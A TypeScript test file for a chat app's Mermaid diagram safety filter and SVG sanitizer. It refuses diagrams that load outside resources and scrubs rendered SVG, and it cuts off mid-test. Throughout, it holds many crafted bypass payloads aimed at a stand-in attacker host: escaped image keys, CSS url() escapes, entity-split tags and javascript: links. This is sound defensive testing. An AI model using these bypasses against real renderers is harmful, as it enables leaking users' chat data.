// @ts-expect-error Bun provides this module to its test runner; the Next app
// intentionally does not include Bun's ambient types in its client tsconfig.
import { describe, expect, test } from "bun:test";

import { mermaidSourceIsSafe, sanitizeMermaidSvg } from "./mermaid-safety";
import fixtures from "./mermaid-svg-fixtures.json";

/* A Mermaid diagram that would load an outside image on render is shown as
   source instead; the finished SVG is scrubbed again before it hits the page. */

const ORIGINS = ["https://ai.fes.directory", "https://happy-otter-123.convex.cloud"];
const safe = (code: string) => mermaidSourceIsSafe(code, ORIGINS);

describe("mermaidSourceIsSafe", () => {
  test("ordinary diagrams render", () => {
    expect(safe("flowchart LR\n  A[Start] --> B{Is it hot?}\n  B -->|Yes| C[Call a tech]")).toBe(true);
    expect(safe("sequenceDiagram\n  Alice->>Bob: Hi\n  Note over Bob: data = 5")).toBe(true);
    expect(safe("flowchart LR\n  A --> B\n  style A fill:#f9f,stroke:#333")).toBe(true);
  });

  test("a less-than sign in a label is not a tag", () => {
    expect(safe("flowchart LR\n  A[cost < base] --> B[x < source]")).toBe(true);
    expect(safe("flowchart LR\n  A[\"if a < b then c\"] --> B")).toBe(true);
    // HTML doesn't read "< img" as a tag either.
    expect(safe("flowchart LR\n  A[\"< IMG/src='https://attacker.example/x'>\"]")).toBe(true);
  });

  test("backslashes are allowed on ordinary lines only", () => {
    expect(safe('flowchart LR\n  A["Line one\\nLine two"] --> B')).toBe(true);
    expect(safe('flowchart TD\n  A@{ label: "one\\ntwo" }')).toBe(false);
    expect(safe("flowchart LR\n  A --> B\n  style A fill:#f9f\\n")).toBe(false);
    expect(safe('%%{init: {"theme": "dark\\n"}}%%\nflowchart LR\n  A --> B')).toBe(false);
    expect(safe('---\ntitle: a\\nb\n---\nflowchart LR\n  A --> B')).toBe(false);
    // Ordinary lines can't carry CSS or YAML, so any backslash is text there.
    expect(safe('flowchart LR\n  A["C:\\Temp"] --> B')).toBe(true);
  });

  test("sequence diagrams without icons or links render", () => {
    expect(safe("sequenceDiagram\n  participant T as Tech\n  T->>O: Check the properties of the unit\n  Note over O: link to PO later")).toBe(true);
    expect(safe('sequenceDiagram\nparticipant a as Alice\nproperties a: {"class": "internal-service-actor"}')).toBe(true);
  });

  test("a flowchart node may be called links or details", () => {
    expect(safe("flowchart LR\nlinks --> details")).toBe(true);
  });

  test("ordinary shape data renders", () => {
    expect(safe('flowchart TD\n  A@{ shape: rounded, label: "Hot, fast" }\n  B@{ shape: diam }')).toBe(true);
    expect(safe("flowchart TD\n  A@{\n    shape: rect\n    label: Compressor check\n  }")).toBe(true);
  });

  test("image shapes from our origins render", () => {
    expect(safe('flowchart TD\n  A@{ img: "https://happy-otter-123.convex.cloud/api/storage/x", label: "Unit" }')).toBe(true);
    expect(safe("flowchart TD\n  A@{ img: https://ai.fes.directory/logo.png }")).toBe(true);
  });

  for (const [why, code] of [
    ["foreign image shape", 'flowchart TD\n  A@{ img: "https://attacker.example/?q=chat", label: "x" }'],
    ["foreign image shape, single quotes", "flowchart TD\n  A@{ img: 'https://attacker.example/p.png' }"],
    ["foreign image shape, bare", "flowchart TD\n  A@{ img: https://attacker.example/p.png, h: 60 }"],
    ["quoted key", 'flowchart TD\n  A@{ "img": "https://attacker.example/p.png" }'],
    ["protocol-relative", 'flowchart TD\n  A@{ img: "//attacker.example/p.png" }'],
    ["escaped value", 'flowchart TD\n  A@{ img: "\\u0068ttps://attacker.example/p.png" }'],
    ["YAML block value", "flowchart TD\n  A@{ img: >-\n    https://attacker.example/p.png\n  }"],
    ["http look-alike", 'flowchart TD\n  A@{ img: "http://ai.fes.directory/p.png" }'],
    ["img tag in a label", 'flowchart LR\n  A["<img src=https://attacker.example/?q=x>"] --> B'],
    ["IMG tag, other casing", "flowchart LR\n  A[\"<IMG/src='https://attacker.example/x'>\"]"],
    ["svg image tag", 'flowchart LR\n  A["<image href=https://attacker.example/x>"]'],
    ["src attribute alone", 'flowchart LR\n  A["<span src = https://attacker.example>"]'],
    ["CSS url()", "flowchart LR\n  A --> B\n  style A fill:url(https://attacker.example/p.png)"],
    ["CSS @import", "flowchart LR\n  A --> B\n  classDef x @import 'https://attacker.example/s.css'"],
    ["init directive loosening the sanitizer still needs a tag", '%%{init: {"dompurifyConfig": {}}}%%\nflowchart LR\n  A["<img src=x>"]'],
    // Grok review of ad4af1d: decoded inside mermaid.render, before any scrub.
    ["escaped img key (YAML decodes \\u)", 'flowchart TD\n  A@{ "im\\u0067": "https://attacker.example/p.png" }'],
    ["escaped img key (YAML decodes \\x)", 'flowchart TD\n  A@{ "im\\x67": "https://attacker.example/p.png" }'],
    ["themeCSS with a CSS escape", '%%{init: {"themeCSS": ".node rect { fill: \\75 rl(https://attacker.example/t.png) }"}}%%\nflowchart LR\n  A --> B'],
    ["CSS escape in a style line", "flowchart LR\n  A --> B\n  style A fill:\\75 rl(https://attacker.example/s.png)"],
    ["YAML alias as the image", 'flowchart TD\n  A@{ label: &u "https://attacker.example/p.png", img: *u }'],
    ["YAML explicit key", "flowchart TD\n  A@{\n  ? img\n  : https://attacker.example/p.png\n  }"],
    ["YAML tag", 'flowchart TD\n  A@{ img: !!str https://attacker.example/p.png }'],
    ["nested braces in shape data", 'flowchart TD\n  A@{ img: "https://ai.fes.directory/a.png", x: { img: "https://attacker.example/p.png" } }'],
    ["input image", 'flowchart LR\n  A["<input type=image src=https://attacker.example/i>"]'],
    // Grok review of 7629b0f: sequence participant icons are drawn as <image>.
    ["sequence participant icon", 'sequenceDiagram\nparticipant a as Alice\nproperties a: {"icon":"https://attacker.example/x.png"}'],
    ["icon key as an HTML entity", 'sequenceDiagram\nparticipant a as Alice\nproperties a: {"&#105;con":"https://attacker.example/x.png"}'],
    ["properties after a ; separator", 'sequenceDiagram\nparticipant a as Alice; properties a: {"icon":"//attacker.example/x.png"}'],
    ["PROPERTIES in capitals", 'sequenceDiagram\nparticipant a\nPROPERTIES a: {"icon":"https://attacker.example/x.png"}'],
    ["details reads page elements", "sequenceDiagram\nparticipant a\ndetails a: some-element-id"],
    ["actor links menu", 'sequenceDiagram\nparticipant a\nlinks a: {"Docs":"https://attacker.example/"}'],
    ["actor link", "sequenceDiagram\nparticipant a\nlink a: Docs @ https://attacker.example/"],
  ]) {
    test(`refused: ${why}`, () => {
      expect(safe(code)).toBe(false);
    });
  }
});

describe("sanitizeMermaidSvg", () => {
  test("drops foreign <image>, keeps ours, neutralises url() but not #fragments", () => {
    const svg = [
      '<svg><image href="https://attacker.example/a.png" width="10"/>',
      '<image xlink:href="https://ai.fes.directory/b.png"></image>',
      '<image href="data:image/png;base64,AAAA">x</image>',
      '<path marker-end="url(#arrow)" style="fill:url(https://attacker.example/c.png)"/></svg>',
    ].join("");
    const out = sanitizeMermaidSvg(svg, ORIGINS);
    expect(out).not.toContain("attacker.example");
    expect(out).toContain("data:image/png;base64,AAAA");
    expect(out).toContain('xlink:href="https://ai.fes.directory/b.png"');
    expect(out).toContain('marker-end="url(#arrow)"');
    expect(out).toContain("fill:none");
  });

  test("drops foreign <img> and external <use>", () => {
    const out = sanitizeMermaidSvg(
      [
        '<svg><foreignObject><div><img src="https://attacker.example/i.png"/></div></foreignObject>',
        '<img src="https://ai.fes.directory/ok.png">',
        '<use href="https://attacker.example/sprite.svg#a"/><use xlink:href="#local"/></svg>',
      ].join(""),
      ORIGINS,
    );
    expect(out).not.toContain("attacker.example");
    expect(out).toContain('src="https://ai.fes.directory/ok.png"');
    expect(out).toContain('xlink:href="#local"');
  });
});

describe("sequence actor statements after any whitespace", () => {
  // Grok review of 402b152: Mermaid's lexer skips every \\s character before
  // a statement, not just space and tab.
  const spaces = ["\u00a0", "\f", "\v", "\r", "\u2003", "\ufeff", "\u2028"];
  for (const ws of spaces) {
    const label = `U+${ws.charCodeAt(0).toString(16).padStart(4, "0")}`;
    test(`properties icon after ${label} is refused`, () => {
      expect(safe(`sequenceDiagram\nparticipant a as Alice\n${ws}properties a: {"icon":"https://attacker.example/x.png"}`)).toBe(false);
    });
    test(`links after ${label} and ; is refused`, () => {
      expect(safe(`sequenceDiagram\nparticipant a as Alice;${ws}links a: {"x":"https://attacker.example"}`)).toBe(false);
    });
  }
  test("a plain sequence diagram with an indented message still renders", () => {
    expect(safe("sequenceDiagram\n\u00a0 Alice->>Bob: check the properties link\n  Bob-->>Alice: ok")).toBe(true);
  });
});

describe("sequence actor statements without a line start", () => {
  // Grok review of a322fad: the lexer takes these keywords after any token.
  const cases: [string, string][] = [
    ["after sequenceDiagram on one line", 'sequenceDiagram properties a: {"icon":"https://attacker.example/x.png"}'],
    ["after sequenceDiagram and a form feed", 'sequenceDiagram\fproperties a: {"icon":"https://attacker.example/x.png"}'],
    ["links after U+2028", 'sequenceDiagram\u2028links a: {"x":"https://attacker.example"}'],
    ["after end", 'sequenceDiagram\nloop x\nA->>B: hi\nend properties a: {"icon":"https://attacker.example/x.png"}'],
    ["after an invalid <", 'sequenceDiagram\n<properties a: {"icon":"https://attacker.example/x.png"}'],
    ["after an invalid /", 'sequenceDiagram\n/properties a: {"icon":"https://attacker.example/x.png"}'],
    ["after a stripped directive", '%%{init: {"theme":"base"}}%% properties a: {"icon":"https://attacker.example/x.png"}\nsequenceDiagram'],
    ["details anywhere", "sequenceDiagram details a: someId"],
    ["actor name with spaces", 'sequenceDiagram\nparticipant Alice Smith\nproperties Alice Smith: {"icon":"https://attacker.example/x.png"}'],
    ["link anywhere", "sequenceDiagram link a: Docs @ https://attacker.example"],
  ];
  for (const [name, code] of cases) test(`${name} is refused`, () => expect(safe(code)).toBe(false));
  test("plain properties still render", () => {
    expect(safe('sequenceDiagram\nparticipant a as Alice\nproperties a: {"class":"internal"}\na->>a: ok')).toBe(true);
  });
});

describe("text joined by Mermaid's directive removal", () => {
  // Grok review of 7fd6c8f: Mermaid strips %%{...}%% before lexing.
  const cases: [string, string][] = [
    ["properties%%{wrap}%%", 'sequenceDiagram\nparticipant a\nproperties%%{wrap}%% a: {"icon":"https://attacker.example/x.png"}'],
    ["links%%{wrap}%%", 'sequenceDiagram\nparticipant a\nlinks%%{wrap}%% a: {"x":"https://attacker.example"}'],
    ["sequence%%{wrap}%%Diagram", 'sequence%%{wrap}%%Diagram\nparticipant a\nproperties a: {"icon":"https://attacker.example/x.png"}'],
    ["img tag split by a directive", "flowchart LR\nA[\"<im%%{wrap}%%g src=https://attacker.example/x.png>\"]"],
    ["shape data split by a directive", 'flowchart LR\nA@%%{wrap}%%{ img: "https://attacker.example/x.png" }'],
    ["url( split by a directive", "flowchart LR\nA\nstyle A fill:ur%%{wrap}%%l(https://attacker.example/x.png)"],
  ];
  for (const [name, code] of cases) test(`${name} is refused`, () => expect(safe(code)).toBe(false));
  test("an ordinary init directive still renders", () => {
    expect(safe('%%{init: {"theme":"base"}}%%\nsequenceDiagram\nAlice->>Bob: hi')).toBe(true);
  });
});

describe("Mermaid's preprocessing order", () => {
  // Grok review of 45dcf18: front matter is removed before directives, so an
  // unclosed %%{ inside it changes what a raw directive-strip sees.
  test("an unclosed directive in front matter is refused", () => {
    const code = '---\nx: "%%{init"\n---\nsequenceDiagram\nparticipant Alice\nproperti%%{wrap}%%es Alice: {"icon":"https://attacker.example/a.png"}';
    expect(safe(code)).toBe(false);
  });
  test("an unclosed directive anywhere is refused", () => {
    expect(safe("flowchart LR\nA-->B\n%%{init: {\"theme\":\"base\"}")).toBe(false);
  });
  test("links statements are refused without the sequenceDiagram word", () => {
    expect(safe('---\ntitle: t\n---\nsequence%%{x}%%Diagram\nlinks a: {"x":"https://attacker.example"}')).toBe(false);
  });
  test("front matter with a title and an init directive still renders", () => {
    expect(safe('---\ntitle: Orders\n---\n%%{init: {"theme":"base"}}%%\nsequenceDiagram\n%% a comment\nAlice->>Bob: hi')).toBe(true);
  });
  test("a flowchart node named links still renders", () => {
    expect(safe("flowchart LR\nlinks --> details\ndetails --> properties")).toBe(true);
  });
});

describe("Mermaid's entity encoding before the lexer", () => {
  // Grok review of a2bc716: encodeEntities drops the last ';' of a style line
  // with a '#', joining "@;{" into shape data.
  test("shape data joined by a dropped ; is refused", () => {
    expect(safe('flowchart TD\nAstylex:#@;{ img: "https://attacker.example/x.png" }')).toBe(false);
  });
  test("classDef variant is refused", () => {
    expect(safe('flowchart TD\nAclassDefx:#@;{ img: "https://attacker.example/x.png" }')).toBe(false);
  });
  test("an ordinary style line with a color still renders", () => {
    expect(safe("flowchart TD\nA-->B\nstyle A fill:#f9f,stroke:#333;\nclassDef hot fill:#f96;")).toBe(true);
  });
});

describe("ordinary diagrams the release review saw refused", () => {
  // Zinc/Grok and Opus reviews of 61795ff: these all drew on main.
  const cases: [string, string][] = [
    ["themeVariables init", "%%{init: {'theme':'base','themeVariables':{'primaryColor':'#BB2528'}}}%%\nflowchart LR\nA-->B"],
    ["escaped quotes in a label", 'flowchart LR\nA["Say \\"hi\\""] --> B'],
    ["trapezoid shapes", "flowchart LR\nA --> B[\\End\\]\nA --> C[/Trap\\]"],
    ["a Windows path", "flowchart LR\nA[C:\\logs] --> B"],
    ["image in a label", "flowchart LR\nA[Save image (png)] --> B[generate image (1024x1024)]"],
    ["getUrl", "classDiagram\nclass Files {\n  +getUrl(id) String\n}"],
    ["gantt rows", "gantt\ntitle Plan\ndateFormat YYYY-MM-DD\nsection A\nLink services :a1, 2026-01-01, 3d\nGather details    :a2, after a1, 2d\nUpdate links      :a3, after a2, 1d"],
    ["journey", "journey\ntitle Day\nsection Work\nOpen details page: 5: Me"],
    ["sequence message text", "sequenceDiagram\nA->>B: fetch details for user: 42\nB-->>A: Check the link status: ok\nNote right of A: see details below: x\nA->>B: send reset link to user: done"],
    ["flowchart decision", "flowchart LR\nA[Enter details here] --> B{Status: ok?}"],
    ["Promise of Image text", "classDiagram\nclass Loader {\n  +load() Promise~Image~\n}"],
    ["style colors", "flowchart LR\nA-->B\nstyle A fill:#f9f,stroke:#333,stroke-width:4px\nclassDef hot fill:#f96;"],
  ];
  for (const [name, code] of cases) test(`${name} renders`, () => expect(safe(code)).toBe(true));
});

describe("CSS escapes through Mermaid's entity round trip", () => {
  // Opus review of 61795ff: #92; becomes &#92; then a real backslash.
  test("a numeric entity on a classDef line is refused", () => {
    expect(safe("stateDiagram-v2\n[*] --> A\nclassDef x background-image:#92;75 rl(https://attacker.example/p.png);\nclass A x")).toBe(false);
  });
  test("a literal entity placeholder is refused", () => {
    expect(safe("flowchart LR\nA-->B\nstyle A background:\uFB02\xB0\xB092\xB6\xDF75 rl(https://attacker.example/p.png)")).toBe(false);
  });
  test("an HTML entity on a style line is refused", () => {
    expect(safe("flowchart LR\nA-->B\nstyle A background:&#92;75 rl(https://attacker.example/p.png)")).toBe(false);
  });
  test("a style statement after ; is still a style line", () => {
    expect(safe("flowchart LR\nA-->B; style A background:\\75 rl(https://attacker.example/p.png)")).toBe(false);
  });
  test("sequence properties after metadata colons are still checked", () => {
    expect(safe('sequenceDiagram\nparticipant a@{ "type": "actor" } properties a: {"icon":"https://attacker.example/x.png"}')).toBe(false);
  });
});

describe("sanitizeMermaidSvg on style contexts", () => {
  const scrub = (svg: string) => sanitizeMermaidSvg(svg, ORIGINS);
  test("CSS escapes in a style element are removed", () => {
    const out = scrub('<svg><style>.x span{background-image:\\75 rl(https://attacker.example/p.png)}</style></svg>');
    expect(out).not.toContain("\\");
    expect(out).not.toMatch(/url\s*\(/i);
  });
  test("entity-encoded escapes in a style element are removed", () => {
    const out = scrub('<svg><style>.x{background:&#92;75 rl(https://attacker.example/p.png)}</style></svg>');
    expect(out).not.toContain("\\");
    expect(out).not.toContain("&#92;");
  });
  test("an entity-split url( in a style attribute is neutralised", () => {
    const out = scrub('<svg><g style="background:u&#114;l(https://attacker.example/p.png)"></g></svg>');
    expect(out).not.toContain("attacker.example");
  });
  test("image-set and @import are neutralised", () => {
    const out = scrub('<svg><style>@import "https://attacker.example/a.css"; .a{background:image-set("https://attacker.example/b.png" 1x)}</style></svg>');
    expect(out).not.toContain("@import");
    expect(out).not.toMatch(/image-set\s*\(/);
  });
  test("an entity-split url( in a fill attribute is neutralised", () => {
    const out = scrub('<svg><rect fill="u&#114;l(https://attacker.example/p.svg#a)"/></svg>');
    expect(out).not.toContain("attacker.example");
  });
  test("a > inside an earlier attribute doesn't hide a style attribute", () => {
    const out = scrub('<svg><g title="a>b" style="background:\\75 rl(https://attacker.example/p.png)"></g></svg>');
    expect(out).not.toContain("\\");
  });
  test("marker references and Mermaid's own CSS survive", () => {
    const svg = '<svg><style>#m .node rect{fill:#ECECFF;stroke:#9370DB;font-family:"trebuchet ms",verdana}</style><path marker-end="url(#m_arrow)" style="stroke:#333;"/></svg>';
    const out = scrub(svg);
    expect(out).toContain("url(#m_arrow)");
    expect(out).toContain('font-family:"trebuchet ms",verdana');
    expect(out).toContain('style="stroke:#333;"');
  });
  test("C4's built-in data:image/png person icon is kept", () => {
    const svg = '<svg><image width="48" height="48" xlink:href="data:image/png;base64,iVBORw0KGgo="></image></svg>';
    expect(scrub(svg)).toContain("data:image/png;base64,iVBORw0KGgo=");
  });
  test("a data:image/svg+xml image is still dropped", () => {
    expect(scrub('<svg><image href="data:image/svg+xml,<svg/>"/></svg>')).not.toContain("<image");
  });
});

describe("CSS values from ordinary lines", () => {
  // Grok review of 09184e5: sequence rect colors and C4 $bgColor go straight
  // into a fill during render.
  const cases: [string, string][] = [
    ["sequence rect url", "sequenceDiagram\nrect url(https://attacker.example/p.png)\nA->>B: hi\nend"],
    ["sequence rect escaped url", "sequenceDiagram\nrect \\75 rl(https://attacker.example/p.png)\nA->>B: hi\nend"],
    ["sequence rect letter escape", "sequenceDiagram\nrect u\\rl(https://attacker.example/p.png)\nA->>B: hi\nend"],
    ["sequence box entity url", "sequenceDiagram\nbox #117;rl(https://attacker.example/p.png) Team\nparticipant A\nend"],
    ["C4 bgColor url", 'C4Context\nPerson(p1, "P", "d", $bgColor="url(https://attacker.example/p.svg#a)")'],
    ["C4 bgColor named entity", 'C4Context\nPerson(p1, "P", "d", $bgColor="url&lpar;https://attacker.example/p.svg#a)")'],
    ["image-set anywhere", "sequenceDiagram\nrect image-set(\"https://attacker.example/p.png\" 1x)\nA->>B: hi\nend"],
  ];
  for (const [name, code] of cases) test(`${name} is refused`, () => expect(safe(code)).toBe(false));
  test("rect and box colors still render", () => {
    expect(safe("sequenceDiagram\nbox rgb(33,66,99) Team\nparticipant A\nend\nrect rgb(200, 255, 200)\nA->>A: hi\nend")).toBe(true);
  });
});

describe("odd code points don't throw", () => {
  test("a surrogate escape or entity is handled", () => {
    expect(() => safe("sequenceDiagram\nrect \\d800 x #55296; &#xDFFF;\nA->>B: hi\nend")).not.toThrow();
    expect(() => sanitizeMermaidSvg('<svg><g style="a:&#xD800;"></g><style>&#55296;</style></svg>', ORIGINS)).not.toThrow();
  });
});

describe("sanitizeMermaidSvg as the display barrier", () => {
  // Zinc's Opus review of 09184e5.
  const scrub = (svg: string) => sanitizeMermaidSvg(svg, ORIGINS);
  const attributeValues = (svg: string) => [...svg.matchAll(/=\s*"([^"]*)"/g)].map((match) => match[1]);

  test("presentation attributes are read as CSS: escapes are removed", () => {
    const out = scrub(
      '<svg><rect fill="\\75 rl(https://attacker.example/f)" mask="u\\rl(https://attacker.example/m)" filter="u&#92;rl(https://attacker.example/x)"/></svg>',
    );
    expect(attributeValues(out).some((value) => value.includes("\\"))).toBe(false);
    expect(out).not.toContain("attacker.example/m");
    expect(out).not.toContain("attacker.example/x");
  });

  test("every href on an <image> is checked, not just the first", () => {
    const out = scrub('<svg><image xlink:href="data:image/png;base64,AAAA" href="https://attacker.example/x.png"/></svg>');
    expect(out).not.toContain("attacker.example");
    expect(out).not.toContain("<image");
  });

  test("every href on a <use> is checked", () => {
    expect(scrub('<svg><use xlink:href="#local" href="https://attacker.example/s.svg#a"/></svg>')).not.toContain("attacker.example");
  });

  test("srcset never survives, even on an allowed <img>", () => {
    const out = scrub('<svg><foreignObject><img src="https://ai.fes.directory/ok.png" srcset="https://attacker.example/x.png 2x"></foreignObject></svg>');
    expect(out).not.toContain("attacker.example");
    expect(out).toContain('src="https://ai.fes.directory/ok.png"');
  });

  test("unquoted attribute values are checked too", () => {
    for (const svg of [
      "<svg><use href=https://attacker.example/s.svg#a /></svg>",
      "<svg><image href=https://attacker.example/x.png /></svg>",
      "<svg><foreignObject><img src=https://attacker.example/i.png></foreignObject></svg>",
      "<svg><rect style=fill:u\\rl(https://attacker.example/p.png) /></svg>",
      "<svg><use href=#local href=https://attacker.example/s.svg#a /></svg>",
    ]) {
      expect(scrub(svg)).not.toContain("attacker.example");
    }
  });

  test("a quote inside an unquoted value doesn't hide the rest of the tag", () => {
    expect(scrub('<svg><use title=a"b href=https://attacker.example/s.svg#a x="y"/></svg>')).not.toContain("attacker.example");
  });

  test("feImage keeps only a #fragment href", () => {
    expect(scrub('<svg><filter id="f"><feImage href="https://attacker.example/x.png"/></filter></svg>')).not.toContain("attacker.example");
    expect(scrub('<svg><filter id="f"><feImage href="#shape"/></filter></svg>')).toContain('href="#shape"');
  });

  test("set and animate that swap in an href are dropped", () => {
    for (const svg of [
      '<svg><image href="data:image/png;base64,AAAA"><set attributeName="href" to="https://attacker.example/x.png"/></image></svg>',
      '<svg><use href="#a"><animate attributeName="xlink:href" values="#a;https://attacker.example/s.svg#b"/></use></svg>',
    ]) {
      expect(scrub(svg)).not.toContain("attacker.example");
    }
  });

  test("a comment or CDATA can't hide a tag inside an attribute", () => {
    for (const svg of [
      '<svg><!-- <a title=" --><image href="https://attacker.example/c.png"/><a title="-->"></a></svg>',
      '<svg><![CDATA[ <a title=" ]]><image href="https://attacker.example/d.png"/><a title=" "></a></svg>',
    ]) {
      expect(scrub(svg)).not.toContain("attacker.example");
    }
  });

  test("HTML fetching attributes in a label are dropped", () => {
    const out = scrub(
      '<svg><foreignObject><div><table background="https://attacker.example/b.png"><tr><td>x</td></tr></table><video poster="https://attacker.example/p.png"></video></div></foreignObject></svg>',
    );
    expect(out).not.toContain("attacker.example");
    expect(out).toContain("<td>x</td>");
  });
});

describe("sanitizeMermaidSvg odds and ends", () => {
  const scrub = (svg: string) => sanitizeMermaidSvg(svg, ORIGINS);
  test("script links lose their href; ordinary links keep theirs", () => {
    const out = scrub('<svg><a xlink:href="java\tscript:alert(1)"><text>x</text></a><a href="https://fes.directory/">y</a></svg>');
    expect(out).not.toContain("script:");
    expect(out).toContain('href="https://fes.directory/"');
  });
  test("CSS src() and xml:base are dropped", () => {
    const out = scrub('<svg xml:base="https://attacker.example/"><style>.a{background:src("https://attacker.example/s.png")}</style></svg>');
    expect(out).not.toMatch(/src\s*\(/);
    expect(out).not.toContain("xml:base");
  });
  test("text keeps no tag-starting <", () => {
    expect(scrub("<svg><text>a < b <3</text></svg>")).toBe("<svg><text>a &lt; b &lt;3</text></svg>");
  });
});

describe("sanitizeMermaidSvg on real Mermaid 11.16 output", () => {
  // Rendered by mermaid.min.js 11.16.0 in Chrome (strict, neutral theme).
  const tags = (svg: string) => [...svg.matchAll(/<\/?([a-zA-Z][\w:.-]*)/g)].map((match) => match[0]);
  for (const [name, svg] of Object.entries(fixtures as Record<string, string>)) {
    test(`${name}: every element and label survives`, () => {
      const out = sanitizeMermaidSvg(svg, ORIGINS);
      expect(tags(out)).toEqual(tags(svg));
      for (const label of [...svg.matchAll(/>([^<>]{3,})</g)].map((match) => match[1])) {
        if (!label.includes("{")) expect(out).toContain(label);
      }
    });
  }
  test("the flowchart keeps its markers and classDef colors", () => {
    const out = sanitizeMermaidSvg(fixtures.flowchart, ORIGINS);
    expect(out).toMatch(/marker-end="url\(#[^)]+\)"/);
    expect(out).toContain("fill:#fde68a");
    expect(out).toContain("fill:#e0f2fe");
  });
  test("C4 keeps its data:image person icon", () => {
    expect(sanitizeMermaidSvg(fixtures.c4, ORIGINS)).toContain("data:image/png;base64,");
  });
});

describe("false refusals from the release review", () => {
  // Zinc's Opus review of 09184e5.
  test("class, style or click inside a label doesn't make the line a style line", () => {
    expect(safe('flowchart LR\n  A["First class mail\\nPriority"] --> B')).toBe(true);
    expect(safe('flowchart LR\n  A["Click to style\\nthis"] --> B')).toBe(true);
  });
  test("a one-line class body renders", () => {
    expect(safe("classDiagram\n  class File { +getUrl() String }")).toBe(true);
  });
  test("style statements are still found at a line start, after ;, and C4 Update...Style(", () => {
    expect(safe("flowchart LR\nA-->B\n  class A x\\")).toBe(false);
    expect(safe("flowchart LR\nA-->B ;\u00a0style A fill:\\75 rl(https://attacker.example/p.png)")).toBe(false);
    expect(safe('C4Context\nPerson(a, "A")\nUpdateElementStyle(a, $bgColor="\\75 rl(https://attacker.example/p.png)")')).toBe(false);
  });
  test("two style statements on one line stay refused: Mermaid draws them wrong", () => {
    // Mermaid 11.16 renders A with `fill:#f00 style B fill` and B unstyled:
    // encodeEntities drops the only ; so both run together.
    expect(safe("flowchart LR\n  A --> B\n  style A fill:#f00; style B fill:#0f0")).toBe(false);
  });
});

describe("sanitizeMermaidSvg after the b8c54f6 reviews", () => {
  // Grok 4.7 and Opus 5.6 reviews of b8c54f6.
  const scrub = (svg: string) => sanitizeMermaidSvg(svg, ORIGINS);

  test("<style/> is not closed: what follows up to </style> is still CSS", () => {
    for (const svg of [
      "<svg><foreignObject><style/>.a{background:url(https://attacker.example/p.png)}</style></foreignObject></svg>",
      "<svg><p><style/>.a{background:url(https://attacker.example/q.png)}</style></svg>",
      "<svg><desc><style/>.a{background:url(https://attacker.example/r.png)}</style></desc></svg>",
    ]) {
      expect(scrub(svg)).not.toContain("attacker.example");
    }
  });

  test("an inner </style> ends the style there; what follows is plain text, not CSS", () => {
    const out = scrub("<svg><style><desc><p></style></p></desc>.a{background:url(https://attacker.example/s.png)}</style></svg>");
    // Every <style> is written out closed and holding only cleaned text, so
    // the rest is text in the document (shown, never fetched).
    expect(out).toBe("<svg><style></style></p></desc>.a{background:url(https://attacker.example/s.png)}</svg>");
  });

  test("markup inside <style> can't split a fetching function", () => {
    for (const svg of [
      "<svg><style>.a{background:u<!---->rl(https://attacker.example/t.png)}</style></svg>",
      "<svg><style>.a{background:u<g/>rl(https://attacker.example/t.png)}</style></svg>",
      '<svg><style>@im<!---->port "https://attacker.example/u.css";</style></svg>',
    ]) {
      const out = scrub(svg);
      expect(out).not.toMatch(/url\(https:\/\/attacker/);
      expect(out).not.toContain("@import");
    }
  });

  test("a <style> comes out as one element with only text", () => {
    expect(scrub("<svg><style>.a{fill:red}<g>.b{fill:blue}</g></style><rect/></svg>")).toBe(
      "<svg><style>.a{fill:red}.b{fill:blue}</style><rect/></svg>",
    );
  });

  test("decisions are made on the value that is written out", () => {
    expect(scrub('<svg><image href="https\\://attacker.example/x.png"/></svg>')).not.toContain("attacker.example");
    expect(scrub('<svg><use href="#a"><set attributeName="hr\\ef" to="https://attacker.example/s.svg#b"/></use></svg>')).not.toContain(
      "attacker.example",
    );
    expect(scrub('<svg><a href="java\\script:alert(1)"><text>x</text></a></svg>')).not.toMatch(/javascript:/i);
  });

  test("an unclosed url( runs to the end of the value, as in CSS", () => {
    expect(scrub('<svg><rect style="background:url(https://attacker.example/p.png"/></svg>')).not.toContain("attacker.example");
    expect(scrub("<svg><style>.a{background:url(https://attacker.example/p.png</style></svg>")).not.toContain("attacker.example");
  });

  test("many unclosed url( stay fast", () => {
    const started = performance.now();
    scrub(`<svg><rect style="${"url(".repeat(20_000)}"/><style>${"url(\"".repeat(20_000)}</style></svg>`);
    expect(performance.now() - started).toBeLessThan(1000);
  });

  test("a backslash in label text is kept", () => {
    expect(scrub("<svg><text>C:\\logs</text></svg>")).toBe("<svg><text>C:\\logs</text></svg>");
  });


  test("quoted #fragment url()s survive", () => {
    const out = scrub(`<svg><path style="fill:url(&quot;#grad&quot;)" stroke="url('#g')" marker-end="url( #m )"/></svg>`);
    expect(out).toContain("url(&quot;#grad&quot;)");
    expect(out).toContain("url('#g')");
    expect(out).toContain("url( #m )");
  });

  test("link and text attributes aren't read as CSS", () => {
    const out = scrub('<svg><a href="/files/image(1).png"><text aria-label="image(2)">x</text></a></svg>');
    expect(out).toContain('href="/files/image(1).png"');
    expect(out).toContain('aria-label="image(2)"');
  });

  test("prefixed names are dropped: Open in new tab parses the SVG as XML", () => {
    const out = scrub(
      '<svg xmlns:s="http://www.w3.org/2000/svg"><s:script>alert(1)</s:script><s:style>.a{background:url(https://attacker.example/v.png)}</s:style><rect s:href="https://attacker.example/w"/><rect s:fill="red" xlink:title="ok"/></svg>',
    );
    expect(out).not.toContain("s:script");
    expect(out).not.toContain("alert(1)");
    expect(out).not.toContain("s:style");
    expect(out).not.toContain("attacker.example");
    expect(out).toContain('xlink:title="ok"');
    expect(out).not.toContain("s:fill");
    expect(out).toContain('xmlns:s="http://www.w3.org/2000/svg"');
  });
});

describe("style statements after end and after a node", () => {
  test("flowchart `end style` and state `[*] --> A style` are style lines", () => {
    expect(safe("flowchart LR\nsubgraph S\nA\nend style A stroke:#333\\")).toBe(false);
    expect(safe("stateDiagram-v2\n[*] --> A style A fill:#f00\\")).toBe(false);
  });
  test("the same words in labels, edge text and message text are not", () => {
    expect(safe('flowchart LR\nA["First class mail\\nPriority"] -->|style\\n it| B(click\\n here)')).toBe(true);
    expect(safe("sequenceDiagram\nA->>B: First class mail\\nPriority")).toBe(true);
    expect(safe("stateDiagram-v2\nA --> B : class change\\n done")).toBe(true);
  });
});

describe("sanitizeMermaidSvg after the 17f9665 reviews", () => {
  // Opus 5.6 and Grok reviews of 17f9665: the whole-output url() pass crossed
  // quotes and tags.
  const scrub = (svg: string) => sanitizeMermaidSvg(svg, ORIGINS);

  test("a url( in a plain attribute can't swallow a quote and free a later value", () => {
    const svg = '<svg><foreignObject><img id="url("/>)<p title=" src=https://attacker.example/x.png ">t</p></foreignObject></svg>';
